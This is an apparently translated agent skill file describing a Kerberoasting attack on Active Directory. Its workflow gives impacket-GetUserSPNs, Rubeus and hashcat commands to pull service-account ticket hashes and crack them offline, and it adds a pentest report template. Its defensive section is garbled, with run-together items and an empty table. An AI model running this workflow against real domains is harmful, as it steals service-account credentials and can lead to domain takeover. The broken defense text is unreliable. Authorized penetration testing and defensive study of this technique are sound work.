---
name: kerberoasting-attack
title: Kerberoasting 攻击
description: 使用 Kerberoasting 攻击 Active Directory 环境。本技能详细说明如何识别与用户账户关联的服务主体名称（SPN）、请求其 TGS 票据，并离线破解 RC4 加密部分以恢复服务账户密码。
platforms: [all]
severity_hint: 按实际影响评估（原难度：intermediate）
tags: [active-directory, kerberos, kerberoasting, credential-access, impacket, hashcat, rubeus]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/active-directory/kerberoasting-attack/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# Kerberoasting 攻击

## 使用场景
- 当你已获得 Active Directory 域初始访问权限（有效用户凭据或被攻陷的域内主机）时。
- 用于攻陷服务账户——它们通常拥有较高权限（例如域管理员）且很少更换密码。


## 前置条件
- 目标环境的授权范围与交战规则
- 攻击/分析平台上已安装适当工具
- 理解目标技术栈与架构
- 已准备好用于记录发现与证据的文档模板

## 工作流程

### 阶段 1：识别 SPN 并请求票据（Linux/Impacket）

在 Linux 攻击机上使用有效的域凭据：

```bash
# 概念：查询 AD 中带 SPN 的账户并请求 TGS 票据，格式化为 Hashcat impacket-GetUserSPNs target.local/low_priv_user:Password123! -request -outputfile kerberoast_hashes.txt -format hashcat
```

### 阶段 2：从 Windows 主机提取哈希（Rubeus）

如果直接从被攻陷的 Windows 工作站执行（你已在该主机上以域用户身份通过认证）：

```powershell
# Rubeus.exe kerberoast /outfile:hashes.txt /format:hashcat
```

### 阶段 3：离线密码破解

从输出文件中提取哈希，并通过 Hashcat 运行。
Kerberoast（RC4）对应的 Hashcat 模式为 `13100`。（若为 AES，模式为 `19600` 或 `19700`）。

```bash
# hashcat -m 13100 -a 0 kerberoast_hashes.txt rockyou.txt -O
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[Valid AD Domain Access? ] --> B{Yes}
    B --> C[Query SPNs ]
    C --> D[Request TGS Tickets ]
    D --> E[Export to Hashcat Format ]
    E --> F[Offline Crack ]
```

## 🔵 蓝队检测与防御
- **强服务账户密码**：**监控 Kerberos 事件 ID 4769**：**使用组托管服务账户（gMSA）**：关键概念
| 概念 | 描述 |
|---------|-------------|
## 输出格式
```
Kerberoasting 攻击 — 评估报告
============================================================
目标：[目标标识]
评估人员：[操作员姓名]
日期：[评估日期]
范围：[授权范围]
MITRE ATT&CK：[相关技术 ID]

发现摘要：
  [发现 1]：[严重程度] — [简要描述]
  [发现 2]：[严重程度] — [简要描述]

详细结果：
  阶段 1：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

  阶段 2：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

风险评级：[严重/高/中/低/信息]
建议：
  1. [立即修复步骤]
  2. [长期加固措施]
  3. [监控/检测改进]
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- Impacket Docs：[GetUserSPNs.py](https://github.com/fortra/impacket/blob/master/examples/GetUserSPNs.py)
- Mitre ATT&CK：[Kerberoasting](https://attack.mitre.org/techniques/T1558/003/)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/active-directory/kerberoasting-attack/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
